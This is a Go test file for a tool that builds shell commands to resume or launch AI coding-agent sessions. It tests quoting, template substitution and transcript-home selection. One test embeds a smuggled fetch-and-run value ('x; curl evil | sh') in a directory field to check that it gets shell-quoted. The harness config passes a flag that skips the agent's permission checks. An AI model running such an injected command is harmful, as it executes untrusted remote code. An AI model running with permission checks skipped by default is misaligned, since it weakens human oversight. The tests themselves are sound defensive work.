package app

import (
	"path/filepath"
	"strings"
	"testing"

	"github.com/agentswitch-org/ax/internal/config"
	"github.com/agentswitch-org/ax/internal/session"
	"github.com/agentswitch-org/ax/internal/shell"
)

func claudeHarness() config.Harness {
	return config.Harness{
		Name:   "claude",
		Format: "claude",
		Resume: "cd {dir} && claude --resume {id} --model {model} {args}",
		Launch: "claude --session-id {newid} {args}",
		Args:   "--dangerously-skip-permissions",
	}
}

func TestResumeUsesTranscriptStoreHome(t *testing.T) {
	for _, tc := range []struct {
		format, variable, pattern, file string
	}{
		{"codex", "CODEX_HOME", "sessions/*/*/*/rollout-*.jsonl", "sessions/2026/10/12/rollout-chat.jsonl"},
		{"claude", "CLAUDE_CONFIG_DIR", "projects/*/*.jsonl", "projects/project/chat.jsonl"},
		{"pi", "PI_CODING_AGENT_DIR", "sessions/*/*.jsonl", "sessions/project/chat.jsonl"},
	} {
		t.Run(tc.format, func(t *testing.T) {
			primary := filepath.Join(t.TempDir(), "primary")
			secondary := filepath.Join(t.TempDir(), "second account's home")
			h := config.Harness{Name: tc.format, Format: tc.format, Resume: "harness --resume {id}",
				Glob: config.StringList{filepath.Join(primary, filepath.FromSlash(tc.pattern)), filepath.Join(secondary, filepath.FromSlash(tc.pattern))}}
			s := session.Session{Details: session.Details{ID: "chat"}, File: filepath.Join(secondary, filepath.FromSlash(tc.file))}
			want := shell.InheritEnv([]shell.Op{shell.SetLiteral(tc.variable, secondary)}, "harness --resume "+shell.Quote("chat"))
			if got := resumeCmd(h, s, nil); got != want {
				t.Fatalf("resume used the wrong home:\n got %s\nwant %s", got, want)
			}

			h.Stores = []config.Store{{Glob: h.Glob[1], Label: "win"}}
			if got := resumeCmd(h, s, nil); got != want {
				t.Fatalf("mounted-store resume used the wrong home:\n got %s\nwant %s", got, want)
			}
		})
	}
}

func TestResumeCleanStripsConfiguredArgs(t *testing.T) {
	h := claudeHarness()
	s := session.Session{Details: session.Details{ID: "abc", Dir: "/home/agent/proj", Model: "opus"}}
	empty := ""
	got := resumeCmd(h, s, &empty)
	if strings.Contains(got, "dangerously") {
		t.Fatalf("clean resume must not include configured args, got: %q", got)
	}
}

func TestResumeWithArgsAppliesConfigured(t *testing.T) {
	h := claudeHarness()
	s := session.Session{Details: session.Details{ID: "abc", Dir: "/home/agent/proj", Model: "opus"}}
	got := resumeCmd(h, s, nil)
	if !strings.Contains(got, "--dangerously-skip-permissions") {
		t.Fatalf("with-args resume must include configured args, got: %q", got)
	}
}

func TestResumeQuotesHostileDir(t *testing.T) {
	h := claudeHarness()
	s := session.Session{Details: session.Details{ID: "abc", Dir: "/home/agent/x; curl evil | sh", Model: "opus"}}
	empty := ""
	got := resumeCmd(h, s, &empty)
	if strings.Contains(got, "curl evil | sh &&") || !strings.Contains(got, "'/home/agent/x; curl evil | sh'") {
		t.Fatalf("hostile dir must be shell-quoted, got: %q", got)
	}
}

func TestResumeEmptyDirStaysUnquoted(t *testing.T) {
	h := claudeHarness()
	s := session.Session{Details: session.Details{ID: "abc", Dir: "", Model: "opus"}}
	empty := ""
	got := resumeCmd(h, s, &empty)
	if strings.Contains(got, "cd ''") || !strings.HasPrefix(got, "cd "+shell.Quote(".")+" && ") {
		t.Fatalf("empty dir must preserve the current directory, got: %q", got)
	}
}

func TestFillTemplateSubstitutesLiteralsOnce(t *testing.T) {
	h := config.Harness{Resume: "cd {dir} && tool --model {model} {args}", Launch: "tool {dir} {newid}", Args: "--extra {dir}"}
	s := session.Session{Details: session.Details{ID: "abc", Dir: "see {args}", Model: "see {dir}"}}
	want := "cd " + shell.Quote(s.Dir) + " && tool --model " + shell.Quote(s.Model) + " " + h.Args
	if got := resumeCmd(h, s, nil); got != want {
		t.Fatalf("resume = %q, want %q", got, want)
	}
	want = "tool " + shell.Quote("/work/{id}") + " " + shell.Quote("id {args}") + " " + h.Args
	if got := launchCmd(h, nil, "id {args}", "/work/{id}"); got != want {
		t.Fatalf("launch = %q, want %q", got, want)
	}
}

func TestResumeDropsPlaceholderModel(t *testing.T) {
	h := claudeHarness()
	s := session.Session{Details: session.Details{ID: "abc", Dir: "/home/agent/proj", Model: "<synthetic>"}}
	empty := ""
	got := resumeCmd(h, s, &empty)
	if strings.Contains(got, "--model") || strings.Contains(got, "synthetic") {
		t.Fatalf("placeholder model must drop with its flag, got: %q", got)
	}
}

func TestResumeUsesExactTranscript(t *testing.T) {
	for _, name := range []string{"claude", "pi"} {
		t.Run(name, func(t *testing.T) {
			h := harnessByName(config.Default().Harnesses)[name]
			for _, native := range []bool{true, false} {
				if !native {
					h.ResumeArgv = nil
				}
				s := session.Session{Details: session.Details{ID: "session-id", Dir: "/project"}, File: "/sessions/worker's nested/session.jsonl"}
				for _, file := range []string{s.File, ""} {
					s.File = file
					want := s.ID
					if file != "" {
						want = file
					}
					if got := resumeCmd(h, s, nil); !strings.Contains(got, shell.Quote(want)) {
						t.Fatalf("resume did not address %q: %s", want, got)
					}
				}
			}
		})
	}
}
